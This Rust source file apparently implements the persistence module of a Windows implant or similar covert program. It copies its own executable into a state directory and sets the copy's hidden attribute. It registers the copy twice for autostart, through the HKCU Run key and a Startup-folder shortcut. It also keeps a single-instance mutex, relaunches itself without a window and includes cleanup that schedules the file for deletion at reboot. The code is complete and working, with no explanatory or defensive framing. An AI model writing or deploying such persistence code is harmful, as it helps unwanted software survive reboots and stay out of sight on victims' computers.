// User-level residency: resident copy, single instance, Run key, Startup shortcut.
use std::path::{Path, PathBuf};

use windows::core::{ComInterface, GUID, PCWSTR};
use windows::Win32::Foundation::HANDLE;
use windows::Win32::Storage::FileSystem::{SetFileAttributesW, FILE_ATTRIBUTE_HIDDEN};
use windows::Win32::System::Com::{
    CoCreateInstance, CoInitializeEx, IPersistFile, CLSCTX_INPROC_SERVER,
    COINIT_APARTMENTTHREADED,
};
use windows::Win32::System::Registry::{
    RegCloseKey, RegCreateKeyExW, RegDeleteValueW, RegSetValueExW, HKEY, HKEY_CURRENT_USER,
    KEY_SET_VALUE, REG_OPTION_NON_VOLATILE, REG_SZ,
};
use windows::Win32::System::Threading::CreateMutexW;
use windows::Win32::UI::Shell::IShellLinkW;

const CLSID_SHELLLINK: GUID = GUID::from_u128(0x00021401_0000_0000_c000_000000000046);

use crate::winhttp::wide;

pub fn target() -> PathBuf {
    crate::state::state_dir().join(format!("{}.exe", crate::config::app()))
}

fn exe() -> PathBuf {
    std::env::current_exe().unwrap_or_else(|_| target())
}

/// Some((handle, already_running)). Keep the handle alive to hold the name.
pub fn mutex() -> Option<(HANDLE, bool)> {
    let name = format!("Local\\{}-1", crate::config::app());
    let w = wide(&name);
    unsafe {
        let h = CreateMutexW(None, true, PCWSTR(w.as_ptr())).ok()?;
        let exists = windows_sys::Win32::Foundation::GetLastError()
            == windows_sys::Win32::Foundation::ERROR_ALREADY_EXISTS;
        Some((h, exists))
    }
}

fn run_key(path: &Path) {
    let sub = wide("Software\\Microsoft\\Windows\\CurrentVersion\\Run");
    let mut key = HKEY::default();
    unsafe {
        if RegCreateKeyExW(
            HKEY_CURRENT_USER,
            PCWSTR(sub.as_ptr()),
            0,
            PCWSTR::null(),
            REG_OPTION_NON_VOLATILE,
            KEY_SET_VALUE,
            None,
            &mut key,
            None,
        )
        .is_err()
        {
            return;
        }
        let name = wide(&crate::config::runkey());
        let val = wide(&format!("\"{}\"", path.display()));
        let bytes = std::slice::from_raw_parts(val.as_ptr() as *const u8, val.len() * 2);
        let _ = RegSetValueExW(key, PCWSTR(name.as_ptr()), 0, REG_SZ, Some(bytes));
        let _ = RegCloseKey(key);
    }
}

fn startup_lnk(path: &Path) -> bool {
    let Some(appdata) = std::env::var_os("APPDATA") else {
        return false;
    };
    let dir = PathBuf::from(appdata)
        .join("Microsoft\\Windows\\Start Menu\\Programs\\Startup");
    let _ = std::fs::create_dir_all(&dir);
    let lnk = dir.join(format!("{}.lnk", crate::config::app()));
    unsafe {
        let _ = CoInitializeEx(None, COINIT_APARTMENTTHREADED);
        let Ok(link) = CoCreateInstance::<_, IShellLinkW>(&CLSID_SHELLLINK, None, CLSCTX_INPROC_SERVER)
        else {
            return false;
        };
        let p = wide(&path.display().to_string());
        if link.SetPath(PCWSTR(p.as_ptr())).is_err() {
            return false;
        }
        let Ok(pf) = link.cast::<IPersistFile>() else {
            return false;
        };
        let l = wide(&lnk.display().to_string());
        pf.Save(PCWSTR(l.as_ptr()), true).is_ok()
    }
}

pub fn install() -> Option<PathBuf> {
    let t = target();
    let cur = exe();
    if cur != t {
        if let Err(e) = std::fs::create_dir_all(crate::state::state_dir()) {
            eprintln!("dbg: mkdir {:?}: {e}", crate::state::state_dir());
        }
        {
            if let Err(e) = std::fs::copy(&cur, &t) {
                // The target may be the running image: an image cannot be
                // overwritten in place, but it can be renamed aside.
                eprintln!("dbg: copy {:?} -> {:?}: {e}; retry via rename", cur, t);
                let old = t.with_extension("old");
                let _ = std::fs::remove_file(&old);
                let _ = std::fs::rename(&t, &old);
                if std::fs::copy(&cur, &t).is_err() {
                    eprintln!("dbg: copy retry failed");
                    return None;
                }
            }
        }
    }
    unsafe {
        let w = wide(&t.display().to_string());
        let _ = SetFileAttributesW(PCWSTR(w.as_ptr()), FILE_ATTRIBUTE_HIDDEN);
    }
    run_key(&t);
    startup_lnk(&t);
    Some(t)
}

pub fn relaunch(path: &Path, args: &[&str]) -> bool {
    use std::os::windows::process::CommandExt;
    std::process::Command::new(path)
        .args(args)
        .creation_flags(0x0800_0000)
        .spawn()
        .is_ok()
}

pub fn uninstall() {
    let t = target();
    // Run value
    unsafe {
        let sub = wide("Software\\Microsoft\\Windows\\CurrentVersion\\Run");
        let mut key = HKEY::default();
        if RegCreateKeyExW(
            HKEY_CURRENT_USER,
            PCWSTR(sub.as_ptr()),
            0,
            PCWSTR::null(),
            REG_OPTION_NON_VOLATILE,
            KEY_SET_VALUE,
            None,
            &mut key,
            None,
        )
        .is_ok()
        {
            let name = wide(&crate::config::runkey());
            let _ = RegDeleteValueW(key, PCWSTR(name.as_ptr()));
            let _ = RegCloseKey(key);
        }
    }
    // Startup link
    if let Some(appdata) = std::env::var_os("APPDATA") {
        let lnk = PathBuf::from(appdata)
            .join("Microsoft\\Windows\\Start Menu\\Programs\\Startup")
            .join(format!("{}.lnk", crate::config::app()));
        let _ = std::fs::remove_file(lnk);
    }
    // Remove the exe on next boot (running image cannot be deleted)
    unsafe {
        let w = wide(&t.display().to_string());
        let _ = windows::Win32::Storage::FileSystem::MoveFileExW(
            PCWSTR(w.as_ptr()),
            PCWSTR::null(),
            windows::Win32::Storage::FileSystem::MOVEFILE_DELAY_UNTIL_REBOOT,
        );
    }
}
